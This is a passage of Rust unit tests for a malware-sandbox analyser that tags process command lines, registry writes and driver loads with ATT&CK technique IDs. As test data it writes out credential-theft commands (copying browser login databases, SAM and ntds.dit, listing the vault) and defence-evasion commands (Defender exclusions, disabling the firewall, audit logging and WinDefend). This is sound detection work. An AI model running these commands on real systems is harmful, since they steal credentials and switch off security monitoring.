            process(107, 100, "xcopy.exe", Some(r"xcopy \\?\C:\a C:\b")),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);

        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn benign_network_commands_are_not_discovery() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(101, 100, "net.exe", Some("net start")),
            process(102, 100, "nltest.exe", Some("nltest /?")),
            process(103, 100, "arp.exe", Some("arp -d")),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);

        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn browser_and_credential_manager_theft_are_described() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "powershell.exe",
                Some(
                    r#"powershell -c Copy-Item "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data" C:\Users\a\AppData\Local\Temp\ld"#,
                ),
            ),
            process(
                102,
                100,
                "vaultcmd.exe",
                Some(r#"vaultcmd /listcreds:"Windows Credentials""#),
            ),
            process(
                103,
                100,
                "esentutl.exe",
                Some(
                    r"esentutl /y C:\Windows\System32\config\SAM /d C:\Users\a\AppData\Local\Temp\sam",
                ),
            ),
            process(
                104,
                100,
                "cmd.exe",
                Some(
                    r"cmd /c copy C:\Windows\NTDS\ntds.dit C:\Users\a\AppData\Local\Temp\ntds.dit",
                ),
            ),
            process(
                105,
                100,
                "powershell.exe",
                Some(
                    r#"powershell -c Copy-Item "$env:LOCALAPPDATA\Google\Chrome Beta\User Data\Default\Login Data" C:\Users\a\AppData\Local\Temp\ld2"#,
                ),
            ),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);
        let techniques = techniques(&findings);

        assert!(techniques.contains(&"T1555.003"), "{findings:?}");
        assert!(techniques.contains(&"T1555.004"), "{findings:?}");
        assert!(techniques.contains(&"T1003.002"), "{findings:?}");
        assert!(techniques.contains(&"T1003.003"), "{findings:?}");
    }

    #[test]
    fn browser_preferences_are_not_a_password_store() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "powershell.exe",
                Some(
                    r#"powershell -c Copy-Item "C:\Users\a\AppData\Local\Google\Chrome\User Data\Default\Preferences" C:\Users\a\AppData\Local\Temp\p"#,
                ),
            ),
            process(102, 100, "vaultcmd.exe", Some("vaultcmd /?")),
            process(
                103,
                100,
                "cmd.exe",
                Some(r"cmd /c dir C:\Windows\System32\config\systemprofile"),
            ),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);

        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn defense_evasion_commands_are_described() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "powershell.exe",
                Some(r"powershell -c Add-MpPreference -ExclusionPath $env:TEMP"),
            ),
            process(
                102,
                100,
                "netsh.exe",
                Some("netsh advfirewall set allprofiles state off"),
            ),
            process(103, 100, "auditpol.exe", Some("auditpol /clear /y")),
            process(
                104,
                100,
                "wevtutil.exe",
                Some("wevtutil sl Security /e:false"),
            ),
            process(105, 100, "net.exe", Some("net stop WinDefend")),
            process(
                106,
                100,
                "powershell.exe",
                Some(r"powershell -c Add-MpPreference -ExclusionPath %APPDATA%"),
            ),
            process(
                107,
                100,
                "powershell.exe",
                Some(r"powershell -c Add-MpPreference -ExclusionPath $env:LOCALAPPDATA"),
            ),
            process(
                108,
                100,
                "wevtutil.exe",
                Some("wevtutil set-log Security /e:false"),
            ),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);
        let techniques = techniques(&findings);

        for technique in ["T1562.001", "T1562.002", "T1562.004"] {
            assert!(
                techniques.contains(&technique),
                "{technique} missing: {findings:?}"
            );
        }
    }

    #[test]
    fn benign_defense_commands_stay_silent() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "powershell.exe",
                Some(r"powershell -c Set-MpPreference -ExclusionPath C:\Tools"),
            ),
            process(
                102,
                100,
                "netsh.exe",
                Some("netsh advfirewall show allprofiles"),
            ),
            process(103, 100, "auditpol.exe", Some("auditpol /get /category:*")),
            process(104, 100, "wevtutil.exe", Some("wevtutil qe Security")),
            process(105, 100, "net.exe", Some("net start WinDefend")),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);

        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn an_unresolved_appinit_value_is_still_described() {
        let processes = vec![process(100, 0, "sample.exe", None)];
        let events = vec![
            etw("registry-set-unmapped", 100, "AppInit_DLLs"),
            etw("registry-set-unmapped", 100, "SomeOtherValue"),
        ];

        let findings = analyze(&processes, Some(100), &events, &[], &[], &[]);

        assert_eq!(techniques(&findings), vec!["T1546.010"]);
    }

    #[test]
    fn phase_two_execution_and_persistence_are_described() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "msiexec.exe",
                Some("msiexec.exe /i http://example.test/a.msi /qn"),
            ),
            process(
                102,
                100,
                "installutil.exe",
                Some(r"installutil.exe /logfile= C:\Users\a\AppData\Local\Temp\evil.dll"),
            ),
            process(
                103,
                100,
                "regasm.exe",
                Some(r"regasm.exe C:\Users\a\AppData\Local\Temp\evil.dll"),
            ),
            process(
                104,
                100,
                "wscript.exe",
                Some(r"wscript.exe //B C:\Users\a\AppData\Local\Temp\evil.vbs"),
            ),
        ];
        let events = vec![
            etw(
                "registry-set",
                101,
                r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows\AppInit_DLLs",
            ),
            etw(
                "registry-set",
                101,
                r"HKLM\SOFTWARE\Microsoft\NetSh\vcdprobe",
            ),
            etw(
                "registry-set",
                101,
                r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages",
            ),
            etw(
                "process-start",
                105,
                r"C:\Users\a\AppData\Local\Temp\svchost.exe",
            ),
        ];

        let findings = analyze(&processes, Some(100), &events, &[], &[], &[]);
        let techniques = techniques(&findings);

        for technique in [
            "T1218.007",
            "T1218.004",
            "T1218.009",
            "T1059.005",
            "T1546.010",
            "T1546.007",
            "T1547.005",
            "T1036.005",
        ] {
            assert!(
                techniques.contains(&technique),
                "{technique} missing: {findings:?}"
            );
        }
    }

    #[test]
    fn phase_two_rules_ignore_system_locations_and_benign_tools() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "msiexec.exe",
                Some(r"msiexec.exe /i C:\Program Files\App\a.msi /qn"),
            ),
            process(
                102,
                100,
                "installutil.exe",
                Some(r"installutil.exe C:\Program Files\App\a.dll"),
            ),
            process(
                103,
                100,
                "regasm.exe",
                Some(r"regasm.exe C:\Program Files\App\a.dll"),
            ),
        ];
        let events = vec![
            etw(
                "registry-set",
                100,
                r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows\AppInit_DLLsBackup",
            ),
            etw(
                "registry-set",
                100,
                r"HKLM\SOFTWARE\Microsoft\NetShell\vcdprobe",
            ),
            etw("process-start", 101, r"C:\Windows\System32\svchost.exe"),
        ];

        let findings = analyze(&processes, Some(100), &events, &[], &[], &[]);

        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn image_load_from_a_user_folder_is_observed() {
        let processes = vec![process(100, 0, "sample.exe", None)];
        let events = vec![
            etw(
                "image-load",
                100,
                r"C:\Users\a\AppData\Local\Temp\payload.dll",
            ),
            etw(
                "image-load",
                100,
                r"C:\Users\a\AppData\Local\Temp\sample.exe",
            ),
            etw("image-load", 100, r"C:\Windows\System32\ntdll.dll"),
            etw("image-load", 999, r"C:\Users\a\Desktop\foreign.dll"),
        ];

        let findings = analyze(&processes, Some(100), &events, &[], &[], &[]);

        assert_eq!(techniques(&findings), vec!["T1129"]);
        assert!(findings[0].detail.contains("payload.dll"), "{findings:?}");
    }

    #[test]
    fn a_dll_sideload_candidate_is_not_the_generic_module() {
        let processes = vec![process(100, 0, "sample.exe", None)];
        let events = vec![
            etw(
                "image-load",
                100,
                r"C:\Users\a\AppData\Local\Temp\version.dll",
            ),
            etw(
                "image-load",
                100,
                r"C:\Users\a\AppData\Local\Temp\payload.dll",
            ),
        ];

        let findings = analyze(&processes, Some(100), &events, &[], &[], &[]);

        assert_eq!(techniques(&findings), vec!["T1574.002", "T1129"]);
        assert!(findings[0].detail.contains("version.dll"));
    }

    #[test]
    fn a_listed_dll_in_system32_is_not_a_sideload_candidate() {
        let processes = vec![process(100, 0, "sample.exe", None)];
        let events = vec![etw("image-load", 100, r"C:\Windows\System32\version.dll")];

        assert!(analyze(&processes, Some(100), &events, &[], &[], &[]).is_empty());
    }

    #[test]
    fn sandboxie_box_path_image_load_is_observed() {
        let processes = vec![process(100, 0, "sample.exe", None)];
        let events = vec![etw(
            "image-load",
            100,
            r"C:\Sandbox\a\Box\user\current\AppData\Local\Temp\vcd-probe\probe.dll",
        )];

        let findings = analyze(&processes, Some(100), &events, &[], &[], &[]);

        assert_eq!(techniques(&findings), vec!["T1129"]);
    }

    #[test]
    fn a_box_hive_run_key_is_a_snapshot_finding() {
        let processes = vec![process(100, 0, "sample.exe", None)];
        let changes =
            vec![r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\VcdHiveProbe".to_string()];
        let findings = analyze(&processes, Some(100), &[], &changes, &[], &[]);
        assert!(
            findings
                .iter()
                .any(|finding| finding.title == "Run/RunOnce registry key"
                    && finding.detail.contains("(snapshot)"))
        );
    }

    #[test]
    fn a_run_write_seen_by_the_trace_and_the_snapshot_is_one_finding() {
        let events = vec![etw(
            "registry-set",
            7,
            r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\VcdHiveProbe",
        )];
        let changes =
            vec![r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\VcdHiveProbe".to_string()];
        let findings = analyze(&[], None, &events, &changes, &[], &[]);
        assert_eq!(techniques(&findings), vec!["T1547.001"]);
        assert!(findings[0].detail.contains("(pid 7)"));
    }

    #[test]
    fn the_other_hive_persistence_values_are_snapshot_findings() {
        let processes = vec![process(100, 0, "sample.exe", None)];
        let changes = vec![
            r"HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run\VcdHiveProbe"
                .to_string(),
            r"HKCU\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\AppSetup".to_string(),
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Windows\Load".to_string(),
            r"HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run\VcdHiveProbe"
                .to_string(),
        ];
        let findings = analyze(&processes, Some(100), &[], &changes, &[], &[]);
        for change in &changes {
            assert!(
                findings
                    .iter()
                    .any(|finding| finding.detail.contains(change.as_str())
                        && finding.detail.contains("(snapshot)")),
                "no snapshot finding for {change}: {findings:?}"
            );
        }
    }

    #[test]
    fn a_driver_loaded_from_a_user_folder_is_observed() {
        let processes = vec![process(100, 0, "sample.exe", None)];
        let events = vec![
            SandboxEtwEvent {
                at_ms: 0,
                kind: "driver-load".to_string(),
                pid: None,
                detail: r"C:\Users\a\AppData\Local\Temp\vcd-beep.sys".to_string(),
            },
            SandboxEtwEvent {
                at_ms: 0,
                kind: "driver-load".to_string(),
                pid: None,
                detail: r"C:\Windows\System32\drivers\beep.sys".to_string(),
            },
            SandboxEtwEvent {
                at_ms: 0,
                kind: "driver-load-failed".to_string(),
                pid: None,
                detail: r"C:\Users\a\AppData\Local\Temp\vcd-fail.sys".to_string(),
            },
            SandboxEtwEvent {
                at_ms: 0,
                kind: "driver-policy".to_string(),
                pid: None,
                detail: r"C:\Users\a\AppData\Local\Temp\evil.sys".to_string(),
            },
            SandboxEtwEvent {
                at_ms: 0,
                kind: "driver-policy".to_string(),
                pid: None,
                detail: r"C:\Users\a\AppData\Local\Temp\user.dll".to_string(),
            },
        ];

        let findings = analyze(&processes, Some(100), &events, &[], &[], &[]);

        assert!(
            findings
                .iter()
                .any(|finding| finding.title == "Kernel driver loaded from a user folder")
        );
        assert!(
            findings
                .iter()
                .any(|finding| finding.title == "Kernel driver load attempted from a user folder")
        );
        assert!(
            findings
                .iter()
                .any(|finding| finding.title == "Kernel driver failed signature policy")
        );
        assert!(
            !findings
                .iter()
                .any(|finding| finding.detail.contains("System32")
                    || finding.detail.ends_with(".dll"))
        );
    }

    #[test]
    fn stream_names_with_a_pipe_are_not_zone_identifier() {
        let processes = vec![process(100, 0, "sample.exe", None)];
        let streams = vec![
            r"C:\f||leading|8".to_string(),
            r"C:\f|Zone.Identifier|hidden|3".to_string(),
            r"C:\f|Zone.Identifier|3".to_string(),
        ];
        let findings = analyze_with_connections(
            &processes,
            Some(100),
            &[],
            &[],
            &[],
            &[],
            &streams,
            &[],
            NetworkEvidence::new(&[], false),
        );
        assert!(
            findings
                .iter()
                .any(|finding| finding.title == "Alternate data stream"
                    && finding.detail.contains("|leading"))
        );
        assert!(
            findings
                .iter()
                .any(|finding| finding.title == "Alternate data stream"
                    && finding.detail.contains("Zone.Identifier|hidden"))
        );
        assert!(
            !findings
                .iter()
                .any(|finding| finding.title == "Alternate data stream"
                    && finding.detail.ends_with("Zone.Identifier|3"))
        );
    }

    #[test]
    fn alternate_streams_and_reparse_points_are_observed() {
        let processes = vec![process(100, 0, "sample.exe", None)];
        let streams = vec![
            r"C:\Users\a\AppData\Local\Temp\vcd-ads.txt|secret|8".to_string(),
            r"C:\Users\a\AppData\Local\Temp\vcd-ads.txt|Zone.Identifier|3".to_string(),
        ];
        let reparse = vec![r"C:\Users\a\AppData\Local\Temp\vcd-junction|C:\Windows".to_string()];

        let findings = analyze_with_connections(
            &processes,
            Some(100),
            &[],
            &[],
            &[],
            &[],
            &streams,
            &reparse,
            NetworkEvidence::new(&[], false),
        );

        assert!(
            findings
                .iter()
                .any(|finding| finding.title == "Alternate data stream"
                    && finding.detail.contains("secret"))
        );
        assert!(
            findings
                .iter()
                .any(|finding| finding.title == "Reparse point"
                    && finding.detail.contains("junction"))
        );
        assert!(
            !findings
                .iter()
                .any(|finding| finding.detail.contains("Zone.Identifier"))
        );
    }
}
